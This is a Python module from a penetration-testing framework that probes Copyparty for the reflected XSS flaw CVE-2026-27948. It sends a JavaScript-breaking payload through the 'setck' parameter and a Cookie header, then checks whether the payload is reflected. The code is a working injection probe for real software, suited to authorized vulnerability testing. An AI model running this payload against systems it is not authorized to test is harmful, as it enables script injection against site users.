#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-27948 — Copyparty setck reflected XSS (marker-based)."""

from __future__ import annotations

import secrets

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Copyparty CVE-2026-27948 setck XSS probe",
        "description": (
            "Uses a unique cplng marker via setck and Cookie to confirm "
            "reflection in HTML/JS paths (no alert execution required)."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-27948"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-27948"],
        "tags": ["copyparty", "xss", "cve-2026-27948", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["risk_signals"],
            "chain": {
                "suggested_followups": ["scanner/http/copyparty_cve_2026_27948_detect"],
            },
        },
    }

    def run(self):
        marker = f"kitty{secrets.token_hex(3)}"
        inj = f'{marker}";alert(document.domain)//'
        enc = f"cplng={marker}%22%3Balert(document.domain)%2F%2F"
        warm = self.http_request("GET", f"/?setck={enc}", allow_redirects=False)
        if not warm or int(warm.status_code or 0) != 200:
            print_error("setck request failed")
            return False
        r = self.http_request(
            "GET",
            "/",
            headers={"Cookie": f"cplng={inj}"},
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("Cookie reflection request failed")
            return False
        body = r.text or ""
        if f'"{marker}";alert(document.domain)//' not in body:
            print_error("Marker not reflected in body")
            return False
        if f'/.cpr/tl/{marker}";alert(document.domain)//.js' not in body:
            print_error("JS path reflection missing")
            return False
        print_success("Copyparty setck XSS reflection confirmed")
        self.set_info(severity="medium", cve="CVE-2026-27948", marker=marker)
        return True